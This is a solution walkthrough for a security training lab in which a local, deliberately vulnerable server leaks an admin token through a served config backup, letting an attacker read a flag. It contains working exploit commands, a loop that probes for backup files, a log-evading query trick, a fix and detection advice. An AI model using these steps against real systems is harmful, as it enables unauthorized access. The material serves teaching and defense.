# Solution — Lab 18a The attack chain: leaked backup → stolen token → the flag

> **Spoiler warning.** This shows the whole chain and the fix. Try LAB.md steps 1–3 and the two hints first; finding the backup by guessing is the point.
>
> **Time to follow along:** 25–40 min · **Where to run it:** `modules/18-offensive-ops-red-team/labs/attack-chain-flag/`, any OS with Python 3.9+ and `curl` (Linux, macOS, WSL). The server binds to `127.0.0.1:21010` only. Everything is synthetic and read-only: three GET requests, no command execution.

---

## 1. The bug in one paragraph

`vulnerable/server.py` has three weaknesses that line up. First, its static handler serves any path in the `STATIC` map, and that map includes `"/config.bak": ("text/plain", CONFIG_BAK)`: the deploy left a config backup in the web root. Second, the backup (and the live `CONFIG`) contains the secret `ADMIN_API_TOKEN = adm_live_7f3c9a1e2b8d4f60`. Third, `/admin/flag` authenticates with `if token == CONFIG["admin_api_token"]`: a static bearer token, with no user, no session and no expiry, so whoever holds the string *is* the admin. Each weakness looks minor on its own (an info leak, a secret in config, a "simple" API auth). Chained, they hand an unauthenticated visitor the crown-jewel secret in two requests.

## 2. Background you need

* **Initial access through exposed services and leaked secrets** (module README [§4.1](../../README.md#41-exposed-and-vulnerable-services) and [§4.2](../../README.md#42-leaked-secrets)): a served `/config.bak` is T1190 (Exploit Public-Facing Application) feeding T1552.001 (Credentials in Files). Leaked secrets skip exploitation: the attacker just logs in.
* **Attack chains.** Real intrusions are usually several unremarkable weaknesses in a row. Scoring each one alone ("medium: information disclosure") hides the path. Red teams report the **chain**.
* **Static bearer tokens vs sessions.** A static token is a password that never rotates and ends up in config files, backups, logs and chat. A session is minted after authenticating a *user*, is signed by the server, and expires.
* **Defense in depth:** fix every link, so the next regression in one control doesn't reopen the path.

The chain:

```
 attacker (198.51.100.23)              vulnerable app 127.0.0.1:21010
    │ GET /config.bak?cb=1734                │  STATIC map contains /config.bak
    │ ──────────────────────────────────────►│  (query string ignored for routing)
    │ 200  ...ADMIN_API_TOKEN = adm_live_... │
    │ ◄──────────────────────────────────────│
    │ GET /admin/flag                        │  token == CONFIG["admin_api_token"] ?
    │ Authorization: Bearer adm_live_...     │
    │ ──────────────────────────────────────►│
    │ 200 {"flag": "FLAG{...}"}              │
    │ ◄──────────────────────────────────────│
```

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/18-offensive-ops-red-team/labs/attack-chain-flag
```

### Step 1. Start the vulnerable server

```bash
python3 vulnerable/server.py 21010 &
```

```
[vulnerable] listening on http://127.0.0.1:21010
```

The message goes to stderr; the server stays in the background. Note its PID (`echo $!`) so you can stop it later.

### Step 2. Read the code (LAB.md step 1)

The two deliberate mistakes, quoted from `vulnerable/server.py`:

```python
CONFIG = {
    ...
    "admin_api_token": ADMIN_API_TOKEN,          # mistake #1: a secret in config
}
...
STATIC = {
    "/": ("text/html", INDEX_HTML),
    "/index.html": ("text/html", INDEX_HTML),
    "/config.bak": ("text/plain", CONFIG_BAK),   # mistake #2: backup in the served map
}
```

And the third weakness, in `do_GET`:

```python
if raw == "/admin/flag":
    auth = self.headers.get("Authorization", "")
    token = auth[7:] if auth.startswith("Bearer ") else ""
    if token == CONFIG["admin_api_token"]:          # trusts the static token
        self._json(200, {"flag": FLAG}, session="admin-token")
```

Where does the token live? In `CONFIG` (in memory) and in `CONFIG_BAK` (served to anyone). What else can reach it? Anything that can read `/config.bak`.

### Step 3. Guess what a sloppy deploy leaves behind (LAB.md step 2)

```bash
for p in /config.bak /.env /backup.zip /config.json~ /; do
  printf '%-14s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:21010$p"
done
```

```
/config.bak    200
/.env          404
/backup.zip    404
/config.json~  404
/              200
```

Only `/config.bak` (and the index) are served. Against a real target you'd use a wordlist of backup suffixes (`.bak`, `.old`, `.orig`, `.swp`, `~`, `.zip`), and only with written authorization (README §2).

### Step 4. Leak the token

```bash
curl -s http://127.0.0.1:21010/config.bak
```

```
# config.bak  -- automatic backup, DO NOT SHIP
service = widgets-api
env = production
db_host = 127.0.0.1
ADMIN_API_TOKEN = adm_live_7f3c9a1e2b8d4f60
log_level = info
```

### Step 5. Spend it (LAB.md step 3)

Without a token:

```bash
curl -s -i http://127.0.0.1:21010/admin/flag
```

```
HTTP/1.1 401 Unauthorized
Server: widgets/1.0 Python/3.13.18
...
{"error": "unauthorized"}
```

With the stolen token:

```bash
curl -s http://127.0.0.1:21010/admin/flag -H 'Authorization: Bearer adm_live_7f3c9a1e2b8d4f60'
```

```
{"flag": "FLAG{backup_file_leaked_the_admin_token}"}
```

Chain complete. (Your `Server:` header shows your own Python version.)

### Step 6. Run the scripted exploit

```bash
python3 exploit/exploit.py 21010
```

```
[1] leaked admin token from /config.bak: adm_live_7f3c9a1e2b8d4f60
[2] GET /admin/flag with stolen token -> 200
    {"flag": "FLAG{backup_file_leaked_the_admin_token}"}
EXPLOIT SUCCEEDED
```

### Step 7. Look at the telemetry it leaves

Restart the server with an access log to see what the defender gets (lab 18c builds a detection on this):

```bash
kill <PID>                                     # the PID from Step 1
ACCESS_LOG=/tmp/18a_access.jsonl python3 vulnerable/server.py 21010 &
python3 exploit/exploit.py 21010
cat /tmp/18a_access.jsonl
```

The two lines the exploit produces:

```
{"ts": "2026-12-23T20:34:35.338443Z", "src_ip": "198.51.100.23", "method": "GET", "path": "/config.bak?cb=1734", "status": 200, "session": null, "user_agent": "chain-poc/1.0"}
{"ts": "2026-12-23T20:34:35.339363Z", "src_ip": "198.51.100.23", "method": "GET", "path": "/admin/flag", "status": 200, "session": "admin-token", "user_agent": "chain-poc/1.0"}
```

Both `200`. No errors, no alerts by default. The shape (backup read, then admin access, same client, under a second apart) is the signal. Note the `?cb=1734`: the app routes on the path without the query string but logs it verbatim, so a detection matching `path == "/config.bak"` exactly would miss it. `src_ip` comes from `X-Forwarded-For`, which the exploit sets to a synthetic attacker address.

Stop the server before moving on: `kill <PID>`.

### Step 8. Run the patched server

```bash
python3 patched/server.py 21010 &
```

```
[patched] listening on http://127.0.0.1:21010
```

Each link is now broken independently:

```bash
curl -s -w ' [%{http_code}]\n' http://127.0.0.1:21010/config.bak
curl -s -w ' [%{http_code}]\n' http://127.0.0.1:21010/admin/flag -H 'Authorization: Bearer adm_live_7f3c9a1e2b8d4f60'
```

```
{"error": "not found"} [404]
{"error": "login required"} [401]
```

The second line matters: even if you already had the token (from an old backup, a log, a chat paste), the API no longer accepts bearer tokens at all.

```bash
python3 exploit/exploit.py 21010
```

```
[1] GET /config.bak -> 404: no backup served
EXPLOIT FAILED
```

### Step 9. Prove the admin feature still works

```bash
python3 exploit/exploit.py 21010 --legit
```

```
[legit] authenticated admin read the flag as intended
EXPLOIT SUCCEEDED
```

By hand, with `curl`:

```bash
curl -s -w ' [%{http_code}]\n' -d 'username=admin&password=hunter2' http://127.0.0.1:21010/login
curl -s -i -d 'username=admin&password=correct-horse-battery-staple' http://127.0.0.1:21010/login | grep -i -e '^HTTP' -e set-cookie
```

```
{"error": "bad credentials"} [401]
HTTP/1.1 200 OK
Set-Cookie: sid=yJFBBpuKr2M_mxXRBcytyT_j69yUINej.473a67117dfd98c66274de5c36b32bac; HttpOnly; SameSite=Strict; Path=/
```

The cookie is `<random session id>.<HMAC signature>`; yours will differ (random per login, and the signing key is random per server start). Use it:

```bash
curl -s -w ' [%{http_code}]\n' http://127.0.0.1:21010/admin/flag -H 'Cookie: sid=<paste the sid value>'
```

```
{"flag": "FLAG{backup_file_leaked_the_admin_token}"} [200]
```

Tamper with the signature part (replace it with 32 zeros) and you get `{"error": "login required"} [401]`.

Stop the server: `kill <PID>`.

## 4. The exploit, explained line by line

`exploit/exploit.py`:

```python
ATTACKER_IP = "198.51.100.23"  # TEST-NET-2, synthetic
...
req.add_header("X-Forwarded-For", ATTACKER_IP)
req.add_header("User-Agent", "chain-poc/1.0")
```
Every request claims a synthetic client IP so lab 18c can correlate the chain by `src_ip`. (On localhost every request is really from `127.0.0.1`; behind a load balancer apps log the `X-Forwarded-For` client, which is what the server mimics.)

```python
status, body = _get(port, "/config.bak?cb=1734")  # cache-buster also dodges exact-match logs
```
Link 1: guess the backup. The query string is a common trick: it defeats caches and naive log searches, and the app ignores it.

```python
m = re.search(r"ADMIN_API_TOKEN\s*=\s*(\S+)", body)
token = m.group(1)
```
Link 2: extract the secret from the leaked file.

```python
status, body = _get(port, "/admin/flag", {"Authorization": f"Bearer {token}"})
if status == 200 and "FLAG{" in body:
    print("EXPLOIT SUCCEEDED"); return 0
```
Link 3: spend it. Success requires the flag in the body, not just a 200.

```python
def legit(port) -> int:
    status, _, cookie = _post(port, "/login", {"username": "admin", "password": "correct-horse-battery-staple"})
    sid = cookie.split("sid=", 1)[1].split(";", 1)[0]
    status, body = _get(port, "/admin/flag", {"Cookie": f"sid={sid}"})
```
`--legit` is a functional test: a fix that blocks the admin too would be a broken fix. Against the *vulnerable* server `--legit` fails, because it has no `/login` route.

## 5. The fix, explained

The relevant parts of `diff vulnerable/server.py patched/server.py`:

```diff
-ADMIN_API_TOKEN = "adm_live_7f3c9a1e2b8d4f60"  # fake, 16 hex chars
 ...
-    "admin_api_token": ADMIN_API_TOKEN,
 ...
-CONFIG_BAK = ( ... f"ADMIN_API_TOKEN = {ADMIN_API_TOKEN}\n" ... )
+_ADMIN_HASH = hashlib.pbkdf2_hmac("sha256", b"correct-horse-battery-staple", _ADMIN_SALT, 120_000)
+_SESSION_KEY = secrets.token_bytes(32)
+_SESSION_TTL = 900  # 15 min
 ...
-STATIC = {
+STATIC_ALLOW = {
     "/": ("text/html", INDEX_HTML),
     "/index.html": ("text/html", INDEX_HTML),
-    "/config.bak": ("text/plain", CONFIG_BAK),
+    "/login": ("text/html", LOGIN_HTML),
 }
 ...
-            auth = self.headers.get("Authorization", "")
-            token = auth[7:] if auth.startswith("Bearer ") else ""
-            if token == CONFIG["admin_api_token"]:
+            user = self._session_user()
+            if user:
```

plus a new `do_POST` for `/login` that checks the password with PBKDF2 and `hmac.compare_digest`, and on success sets `sid=<id>.<hmac>; HttpOnly; SameSite=Strict; Path=/`.

| Link | Vulnerable | Patched | Why it closes the hole |
|---|---|---|---|
| 1. backup served | `/config.bak` in the served map | `STATIC_ALLOW` lists only public pages | nothing is reachable just because it exists next to the app |
| 2. secret in a file | token in `CONFIG` and `CONFIG_BAK` | no token anywhere | a future leaked backup contains nothing to spend |
| 3. static bearer auth | `Bearer == static token` | signed, server-tracked, 15-minute session after a password login | possession of a string is no longer admin; sessions expire and can't be forged without `_SESSION_KEY` |

Any **one** of these breaks the chain. All three together mean a regression in one (a new backup file appears, or someone re-adds a token for a cron job) still doesn't reopen it. That's what Step 8 showed: the bearer token is refused even before you consider the 404.

Details worth noticing in the patch: the password is stored as a PBKDF2 hash with 120,000 iterations (a fixed demo salt; real systems use a per-user random salt); comparisons use `hmac.compare_digest` (constant time); the cookie is `HttpOnly` (JavaScript can't read it) and `SameSite=Strict` (not sent on cross-site requests).

**What it still does NOT cover:**

* **Session theft.** A stolen live cookie (XSS, shared machine, malware) is still admin for up to 15 minutes. Mitigations: short TTL, re-authentication for sensitive actions, binding sessions to other signals (Modules 08, 09).
* **The admin password.** The problem moved to "can the attacker log in?" A weak or reused admin password brings you to lab 18b. Add MFA.
* **The allowlist rots.** If someone adds a path carelessly, it's served. The durable fix is to serve static assets from a directory that contains *only* public assets, and to keep secrets in a secret manager, never in files next to the app.
* **No logout or server-side revocation endpoint**, and sessions live in process memory (lost on restart, not shared across instances).
* **No rate limiting on `/login`** (that's lab 18b).

## 6. Verify

```bash
bash test.sh
```

```
== exploit vs vulnerable ==
[1] leaked admin token from /config.bak: adm_live_7f3c9a1e2b8d4f60
[2] GET /admin/flag with stolen token -> 200
    {"flag": "FLAG{backup_file_leaked_the_admin_token}"}
EXPLOIT SUCCEEDED
== exploit vs patched ==
[1] GET /config.bak -> 404: no backup served
EXPLOIT FAILED
== functional check vs patched (legit admin) ==
[legit] authenticated admin read the flag as intended
EXPLOIT SUCCEEDED
PASS: chain works on vulnerable, is blocked on patched, legit admin still works
```

`test.sh` first checks that port 21010 is free and aborts with a clear message (`ERROR: port 21010 is already in use ...`, exit 3) if a stale server from a previous run is holding it. Otherwise it starts each server on port 21010 (override with `PORT=...`), runs the exploit, and kills the server.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `test.sh` exits with `ERROR: port 21010 is already in use` (exit 3) | a server you started by hand (or a previous failed run) is still listening on 21010, so test.sh's server couldn't bind and the exploit would hit the wrong process | `fuser -k 21010/tcp` on Linux, `lsof -ti tcp:21010 \| xargs kill` on macOS (or `pgrep -af "server.py 21010"`, then `kill <pid>`); or `PORT=21011 bash test.sh` |
| `OSError: [Errno 98] Address already in use` (macOS: `Errno 48`) when you start a server by hand | something already on 21010 | stop it as above, or pick another port for both server and exploit |
| `kill %1` doesn't stop the server | you started it as `cd ... && python3 ... &`, which backgrounds a subshell | start it as a separate command, or kill by PID from `pgrep` |
| `curl: (7) Failed to connect` | server not running, or still starting | check the `listening on` message; wait a second |
| `--legit` prints `[legit] login failed -> 501` against the vulnerable server | expected: there's no `/login` route (501 = method not implemented) | run `--legit` against `patched/` |
| your patched version blocks the exploit but `--legit` fails | you removed admin access entirely, or the cookie isn't `sid=...` | keep `POST /login` → `Set-Cookie: sid=...` → `GET /admin/flag` with that cookie |
| flag request with your cookie returns 401 | you restarted the server (new signing key, empty session store) or 15 minutes passed | log in again |

## 8. Check your understanding

1. Each of the three weaknesses is "medium" at worst on its own. Why is the chain critical?
<details><summary>Answer</summary>
Together they give an unauthenticated internet user admin access to the crown-jewel secret in two requests. Risk belongs to paths, not individual findings; a red-team report should show the chain and its impact, then the cheapest link to break.
</details>

2. You can only ship one of the three fixes today. Which one, and why?
<details><summary>Answer</summary>
Fix 3 (replace static-token auth with real sessions) protects against the token leaking from <i>anywhere</i>: backups, logs, CI, chat. Fix 1 only closes this one leak path, and fix 2 alone still leaves bearer auth for whatever token replaces it. In practice also rotate the leaked token immediately, since it must be assumed compromised.
</details>

3. Why does the exploit request `/config.bak?cb=1734` rather than `/config.bak`?
<details><summary>Answer</summary>
The app ignores the query string when routing but logs the full path. A cache-buster defeats caches and naive detections that match the exact path <code>/config.bak</code>. Lab 18c's robust rule has to handle it.
</details>

4. The patched session cookie is `sid=<id>.<hmac>`. What stops an attacker from making up their own?
<details><summary>Answer</summary>
The signature is an HMAC of the id under <code>_SESSION_KEY</code>, a random 32-byte key generated at startup that never leaves the server, and the id must also be in the server's session table and unexpired. A guessed id has no valid signature and isn't in the table.
</details>

5. What would you alert on to catch this chain, even with all 200 responses?
<details><summary>Answer</summary>
Any 200 to a backup-suffixed path (<code>.bak</code>, <code>.old</code>, <code>~</code>, <code>.swp</code>), and the sequence "backup or config file read, then admin endpoint access, from the same client within a short window". Normalise the path (strip the query string, decode, lower-case) before matching.
</details>
